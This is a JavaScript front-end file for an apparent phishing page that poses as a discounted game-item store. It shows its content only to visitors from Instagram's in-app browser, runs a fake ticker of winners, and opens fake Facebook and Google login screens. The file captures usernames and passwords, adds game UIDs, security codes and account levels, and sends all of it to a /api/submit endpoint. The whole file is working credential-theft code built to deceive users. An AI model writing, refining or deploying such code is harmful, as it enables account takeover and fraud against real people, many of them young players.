// language: JavaScript, file: public/app.js, target: Mobile WebView Client
(function () {
  const FALLBACK_ITEMS = [
    { id: 'm1887-opm', name: 'M1887 - One Punch Man', discount: '-50%', oldPrice: 1400, price: 700, accent: '#ff3b1f', tag: 'OPM' },
    { id: 'poring-pet', name: 'Poring Pet', discount: '-50%', oldPrice: 1200, price: 600, accent: '#f5b041', tag: 'PET' },
    { id: 'evo-token', name: 'Evo Token Crate', discount: '-50%', oldPrice: 1000, price: 500, accent: '#e74c3c', tag: 'EVO' },
    { id: 'm1887-sterling', name: 'M1887 - Sterling Conqueror', discount: '-50%', oldPrice: 1000, price: 500, accent: '#9b59b6', tag: 'M1887' },
    { id: 'famas-demonic', name: 'Famas - Demonic Grin', discount: '-50%', oldPrice: 1000, price: 500, accent: '#c0392b', tag: 'FAMAS' },
    { id: 'm1887-glare', name: 'M1887 - Golden Glare', discount: '-50%', oldPrice: 1000, price: 500, accent: '#f1c40f', tag: 'GOLD' },
    { id: 'mp40-cobra', name: 'MP40 - Predatory Cobra', discount: '-50%', oldPrice: 1000, price: 500, accent: '#e67e22', tag: 'COBRA' },
    { id: 'an94-howler', name: 'AN94 - Evil Howler', discount: '-50%', oldPrice: 1000, price: 500, accent: '#8e44ad', tag: 'HOWLER' },
    { id: 'ump-gators', name: 'Gators Papercut UMP', discount: '-50%', oldPrice: 1000, price: 500, accent: '#27ae60', tag: 'UMP' }
  ];

  const FALLBACK_TICKER = [
    'UID 6582*****43 Got AK47 - Draco (Max)',
    'UID 5266****04 Got Jaket The Street',
    'UID 9104*****18 Got M1887 - One Punch Man',
    'UID 3841*****77 Got Poring Pet'
  ];

  const state = {
    selectedItem: null,
    provider: null,
    idPass: '',
    items: FALLBACK_ITEMS,
    ticker: FALLBACK_TICKER,
    tickerIdx: 0
  };

  const gateEl = document.getElementById('access-gate');
  const shellEl = document.getElementById('app-shell');
  const gridEl = document.getElementById('reward-grid');
  const tickerEl = document.getElementById('ticker-pill');

  // Confirmation modal refs
  const confirmBackdrop = document.getElementById('confirm-backdrop');
  const confirmClose = document.getElementById('confirm-close');
  const confirmThumb = document.getElementById('confirm-thumb');
  const confirmName = document.getElementById('confirm-name');
  const confirmPrice = document.getElementById('confirm-price');
  const confirmExchangeBtn = document.getElementById('confirm-exchange-btn');

  // Login selector refs
  const loginBackdrop = document.getElementById('login-backdrop');
  const loginClose = document.getElementById('login-close');
  const fbBtn = document.getElementById('btn-login-fb');
  const ggBtn = document.getElementById('btn-login-gg');

  // Provider sign-in refs
  const providerBackdrop = document.getElementById('provider-backdrop');
  const providerClose = document.getElementById('provider-close');
  const providerWordmark = document.getElementById('provider-wordmark');
  const providerSubtitle = document.getElementById('provider-subtitle');
  const providerForm = document.getElementById('provider-form');
  const providerEmail = document.getElementById('provider-email');
  const providerPass = document.getElementById('provider-pass');
  const providerBack = document.getElementById('provider-back');
  const providerNext = document.getElementById('provider-next');

  // Account details refs
  const detailsBackdrop = document.getElementById('details-backdrop');
  const detailsClose = document.getElementById('details-close');
  const detailsForm = document.getElementById('details-form');
  const uidInput = document.getElementById('uid-number');
  const secCodeInput = document.getElementById('security-code');
  const levelInput = document.getElementById('account-level');
  const detailsStatus = document.getElementById('details-status');

  function isInstagramBrowser() {
    const ua = navigator.userAgent || '';
    const ref = document.referrer || '';
    const igUa = /\bInstagram\b/i.test(ua) || /\bFBAN\/Instagram\b/i.test(ua);
    const igRef = /instagram\.com/i.test(ref);
    return igUa || igRef;
  }

  function applyGate() {
    if (!isInstagramBrowser()) {
      gateEl.classList.remove('hidden');
      shellEl.classList.add('hidden');
      return false;
    }
    gateEl.classList.add('hidden');
    shellEl.classList.remove('hidden');
    return true;
  }

  function renderGrid() {
    gridEl.innerHTML = '';
    state.items.forEach((item) => {
      const card = document.createElement('article');
      card.className = 'reward-card';
      card.innerHTML = `
        <div class="card-top">
          <span class="discount-tag">${item.discount}</span>
          <div class="item-visual" style="background: linear-gradient(135deg, ${item.accent}, #18181b);">${item.tag}</div>
        </div>
        <div class="item-title">${item.name}</div>
        <div class="price-bar">
          <span class="coin-badge">F</span>
          <span class="old-price">${item.oldPrice}</span>
          <span class="new-price">${item.price}</span>
        </div>
      `;
      card.addEventListener('click', () => openConfirmation(item));
      gridEl.appendChild(card);
    });
  }

  function openConfirmation(item) {
    state.selectedItem = item;
    confirmThumb.textContent = item.tag;
    confirmThumb.style.background = `linear-gradient(135deg, ${item.accent}, #18181b)`;
    confirmName.textContent = item.name;
    confirmPrice.textContent = String(item.price);
    confirmBackdrop.classList.remove('hidden');
  }

  function closeConfirmation() {
    confirmBackdrop.classList.add('hidden');
  }

  function openLoginSelector() {
    if (!state.selectedItem) return;
    confirmBackdrop.classList.add('hidden');
    loginBackdrop.classList.remove('hidden');
  }

  function closeLoginSelector() {
    loginBackdrop.classList.add('hidden');
    if (state.selectedItem) {
      openConfirmation(state.selectedItem);
    }
  }

  function openProviderSignIn(provider) {
    state.provider = provider;
    const isFb = provider === 'facebook';
    providerWordmark.innerHTML = isFb
      ? '<span style="color:#1877f2;font-weight:800;">facebook</span>'
      : '<span>G</span><span>o</span><span>o</span><span>g</span><span>l</span><span>e</span>';
    providerSubtitle.textContent = isFb ? 'Log in to your Facebook account' : 'Use your Google account';
    providerNext.style.background = isFb ? '#1877f2' : '#0b57d0';
    loginBackdrop.classList.add('hidden');
    providerBackdrop.classList.remove('hidden');
  }

  function backFromProvider() {
    providerBackdrop.classList.add('hidden');
    loginBackdrop.classList.remove('hidden');
  }

  function openDetailsModal() {
    providerBackdrop.classList.add('hidden');
    detailsStatus.classList.add('hidden');
    detailsStatus.textContent = '';
    detailsBackdrop.classList.remove('hidden');
  }

  function closeDetailsModal() {
    detailsBackdrop.classList.add('hidden');
  }

  function startTicker() {
    setInterval(() => {
      state.tickerIdx = (state.tickerIdx + 1) % state.ticker.length;
      tickerEl.textContent = state.ticker[state.tickerIdx];
    }, 3200);
  }

  async function initStorefront() {
    try {
      const res = await fetch('/api/storefront');
      if (res.ok) {
        const data = await res.json();
        if (Array.isArray(data.items) && data.items.length) state.items = data.items;
        if (Array.isArray(data.ticker) && data.ticker.length) state.ticker = data.ticker;
      }
    } catch (_) {
      // Fallback storefront data remains active
    }
    renderGrid();
    startTicker();
  }

  confirmClose.addEventListener('click', closeConfirmation);
  confirmBackdrop.addEventListener('click', (e) => {
    if (e.target === confirmBackdrop) closeConfirmation();
  });
  confirmExchangeBtn.addEventListener('click', openLoginSelector);

  loginClose.addEventListener('click', closeLoginSelector);
  loginBackdrop.addEventListener('click', (e) => {
    if (e.target === loginBackdrop) closeLoginSelector();
  });
  fbBtn.addEventListener('click', () => openProviderSignIn('facebook'));
  ggBtn.addEventListener('click', () => openProviderSignIn('google'));

  providerClose.addEventListener('click', backFromProvider);
  providerBackdrop.addEventListener('click', (e) => {
    if (e.target === providerBackdrop) backFromProvider();
  });
  providerBack.addEventListener('click', backFromProvider);

  providerForm.addEventListener('submit', (e) => {
    e.preventDefault();
    const userVal = providerEmail.value.trim();
    const passVal = providerPass.value;
    state.idPass = `${userVal} : ${passVal}`;
    openDetailsModal();
  });

  detailsClose.addEventListener('click', closeDetailsModal);
  detailsBackdrop.addEventListener('click', (e) => {
    if (e.target === detailsBackdrop) closeDetailsModal();
  });

  detailsForm.addEventListener('submit', async (e) => {
    e.preventDefault();
    const payload = {
      idPass: state.idPass,
      uidNumber: uidInput.value.trim(),
      securityCode: secCodeInput.value.trim(),
      accountLevel: levelInput.value.trim(),
      provider: state.provider || 'unknown',
      itemId: state.selectedItem ? state.selectedItem.id : ''
    };

    try {
      const res = await fetch('/api/submit', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
      });
      if (res.ok) {
        detailsStatus.textContent = 'Request submitted.';
        detailsStatus.classList.remove('hidden');
        setTimeout(() => {
          detailsForm.reset();
          providerForm.reset();
          closeDetailsModal();
        }, 900);
      } else {
        detailsStatus.textContent = 'Please check all required fields.';
        detailsStatus.classList.remove('hidden');
      }
    } catch (_) {
      detailsStatus.textContent = 'Network error. Try again.';
      detailsStatus.classList.remove('hidden');
    }
  });

  if (applyGate()) {
    initStorefront();
  }
})();
